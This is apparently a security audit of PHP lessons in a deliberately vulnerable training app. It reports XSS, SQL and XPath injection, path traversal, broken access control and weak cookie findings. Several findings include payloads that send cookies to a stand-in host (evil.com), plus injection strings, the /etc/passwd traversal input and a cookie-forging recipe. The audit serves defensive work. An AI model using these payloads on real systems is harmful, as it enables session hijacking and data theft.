
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML that is appended to the page content without any HTML-encoding (`htmlspecialchars`). An attacker can submit e.g. `user=<script>document.location='https://evil.com/?c='+document.cookie</script>` (or a payload in `resource`) and have arbitrary JavaScript execute in the browser of anyone viewing the lesson response, enabling session hijacking, defacement, or CSRF against the victim. Note that when the injected `user` doesn't match a known name, `getUserId` returns `-1` and `$userRole[0]['Title']` may error, but the payload in `resource` still renders, and a valid username followed by a payload works for the `user` field.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business-layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-805 (Improper Access Control / missing authorization check)
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {
        ...
        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered for admins (screen 2), but the server-side handler never verifies the logged-in user's role before calling `deleteUser()`. Any authenticated user (e.g., an employee) can submit a forged POST with `action=Delete` and an arbitrary `user` id to delete any account. This is the core business-layer access control flaw the lesson demonstrates.

### [HIGH] IDOR: any user can view any user's sensitive details
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
$userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` fetches and renders details for the attacker-supplied `$_POST['user']` id without checking ownership or role. Any logged-in user (including low-privileged employees) can enumerate ids and retrieve other users' salary, phone, credit card number, and card limit.

### [MEDIUM] Plaintext password storage and comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265, 301, 305-322`
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in cleartext in the database and compared directly. A database compromise (or the IDOR/SQL surface above) exposes all users' credentials.

### [LOW] Reflected XSS in user detail output
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-243`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
- **Explanation**: Database values (`first_name`, `last_name`, etc.) are echoed into HTML without `htmlspecialchars()`. If an attacker can control any stored field (e.g., via registration or data tampering), stored XSS is possible against other users viewing the lists or profile screens.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: When authentication fails, the session data (set at line 76 with the attacker-supplied username) is only deleted inside the `else` branch. If an exception is thrown during the credential comparison (e.g., by omitting the `password` parameter entirely, causing an undefined-index error), the `deleteSessionData()` call is skipped and the catch block grants access. An attacker can log in with any username without knowing the password, achieving authentication bypass.

### [MEDIUM] Reflected XSS via stored session username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The username saved in the session (line 76, `$_POST['username']`) is echoed into the HTML page without `htmlspecialchars()` encoding. An attacker submits a username such as `<script>alert(1)</script>`; on the failed-login path the session is deleted, but via the fail-open path above (or any path where the session persists) the payload is rendered, executing attacker-controlled JavaScript in the victim's browser.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Broken Access Control — Unauthenticated Forced Browsing to Admin Config Page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-284 (Improper Access Control) / CWE-425 (Missing Authorization on Direct Request)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is served to any user who simply navigates to a URL ending in `/conf`. There is no authentication or authorization check whatsoever — no session validation, role check, or CSRF token. An attacker (or any unauthenticated visitor) can bypass the intended UI navigation by directly requesting the guessable `/conf` route and gain access to the admin configuration page, which advertises the ability to reset the admin password. This is a classic forced-browsing / missing-authorization flaw: security relies on the page merely not being linked, rather than on server-side access control.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped username in response
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML output without `htmlspecialchars()` or any output encoding. An attacker can craft a form/auto-submitting page that posts `username=<script>document.location='https://evil.com/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) with `color=green`; when the victim views the response, the injected script executes in the application's origin, enabling session theft or defacement.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: A plaintext password is embedded in source code and is disclosed to any user who submits the correct username and favorite color (line 81). Anyone with access to the source (or able to guess the weak secret "green") obtains the "admin" password. Credentials should never be hardcoded or revealed in responses; use a proper password-reset flow with one-time tokens.

## challenges/single/HTTPOnly/index.php

_No vulnerabilities found._

The file is a deliberately vulnerable training lesson: the non-HttpOnly session cookie (`setcookie(..., false)` at line 60) is the intentional subject of the lesson, not an accidental flaw, and the `$_POST['success']` completion check is part of the lesson framework. No exploitable injection, XSS, or access-control weakness is present in this code.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472 (Assumption of Parameter Name/Value Trust) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The product price is submitted by the client (via a hidden form field) and trusted by the server when computing the amount charged and when deciding whether the purchase/lesson succeeds. An attacker can intercept the POST request and set `price` to an arbitrary value (e.g., `1`), causing the item to be charged at a fraction of its real cost. The price must be validated server-side against a trusted source (e.g., server-side catalog lookup), never taken from the client.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and then concatenated directly into the HTML response without any output encoding (only `\n` is replaced with `<br>` when present). An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) as `username` and, when the resulting page is viewed (e.g., via a crafted link/auto-submitting form), the script executes in the victim's browser session, enabling cookie theft, session hijacking, or defacement. The injected content is also rendered as raw HTML in the "log" display, which is exactly the log-spoofing injection the lesson demonstrates, but here it is exploitable as stored-in-response reflected XSS.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated and unparameterized into the SQL query. An attacker can inject arbitrary SQL (e.g., `101 OR 1=1`, or `UNION SELECT` payloads) to dump or manipulate database contents. Even though this is a training lesson, the injection is real and exploitable against the underlying database.

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is reflected into the HTML response without `htmlspecialchars()` encoding. An attacker can craft a POST request (or a link/form that auto-submits) with a payload such as `"><script>document.location='//evil/?c='+document.cookie</script>` to execute JavaScript in the victim's session context, enabling cookie theft or session hijacking.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal via POST `file` parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory with no validation or canonicalization. An attacker can POST `file=../../../../etc/passwd` (or any absolute path like `/etc/passwd`, since concatenation with an absolute path still resolves outside the directory) to read arbitrary files readable by the web server user, including application config files with credentials.

### [MEDIUM] Reflected XSS via `file` parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` encoding. A crafted POST (e.g., `file=<script>document.location='//evil/?c='+document.cookie</script>`) executes attacker JavaScript in the victim's browser session, enabling session hijacking or defacement. Additionally, the contents of the traversed file (line 92) are injected into the page without encoding, allowing stored-style content injection via any readable file.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content echoed to page
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
The `$emailContent` originates from user-controlled POST data at line 79:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: A user submits arbitrary content in the `content` POST parameter (stage 1), which is stored in the session and later rendered verbatim into the HTML page at stage 2 with no escaping (`htmlspecialchars`/`htmlentities` is never applied). An attacker can inject `<script>...</script>` or other HTML, achieving stored (session-persisting) XSS executed in the victim's browser context. Since the payload persists in the session, any subsequent rendering of stage 2 re-triggers it, and it can be used to hijack the session or perform actions on behalf of the user — particularly ironic given the lesson's topic.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source. In this intentionally vulnerable training lesson this is by design, but in any real deployment hardcoded credentials allow anyone with source access to authenticate.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt (`"12345"`), then "encoded" with a Caesar shift of +1 and a string reversal — both trivially reversible without any secret. An attacker who knows or guesses a username (e.g. `alice`, hardcoded at line 34) can forge a valid cookie offline: compute `strrev(shift+1("alice12345"))` and set `AuthCookie` to that value, gaining authenticated access as any user without credentials. The cookie is also not signed or MACed, so there is no way for the server to detect forgery. Additionally, the salt is hardcoded in source (line 35), so the cookie value is identical across all deployments. A proper fix is a cryptographically signed session token (e.g. HMAC with a server-side secret) or server-side session storage.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath expression without sanitization or parameterization. An attacker can submit a username like `' or '1'='1` (or `'] | /employees/employee['x='x`) to alter the query logic, bypass authentication, and retrieve all employee records (login IDs, account numbers, salaries). The code even treats `count($employees) > 1` as success, making trivially injected tautologies complete the "login." Impact: authentication bypass and disclosure of the entire XML data store. Fix: use `xpath()` with bound variables via `XSLTParameter`-style approaches, or validate/escape input (e.g., reject quotes), or use a library supporting parameterized XPath queries.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped user input in error message
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can submit a `pin` value such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`; since it fails the numeric/length check, the payload is reflected back into the page and executed in the victim's browser, enabling cookie theft (including the JSESSIONID referenced in the hints), session hijacking, and arbitrary client-side actions. Even though this is an intentionally vulnerable training lesson, the reflected XSS is real and exploitable in the code as shown.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into HTML without `htmlspecialchars()` or other encoding. An attacker submits a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is persisted (stored XSS) and executed in the browser of every user who views the lesson page, enabling session hijacking, credential theft, or defacement. (Note: this is an intentional XSS training lesson, but the sink is a real exploitable vulnerability in the code as shown.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unescaped user-supplied message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-controlled `$_POST['message']` is passed to `addMessage()` without any HTML-encoding or sanitization, so it is rendered back into the page. An attacker can submit a message containing `<script>...</script>` or an event handler (e.g. `<img src=x onerror=alert(1)>`) to execute arbitrary JavaScript in the context of any user viewing the page (session/cookie theft, defacement, drive-by attacks). Even though this file is part of an intentionally vulnerable training lesson, the code as written reflects unsanitized input into HTML output.
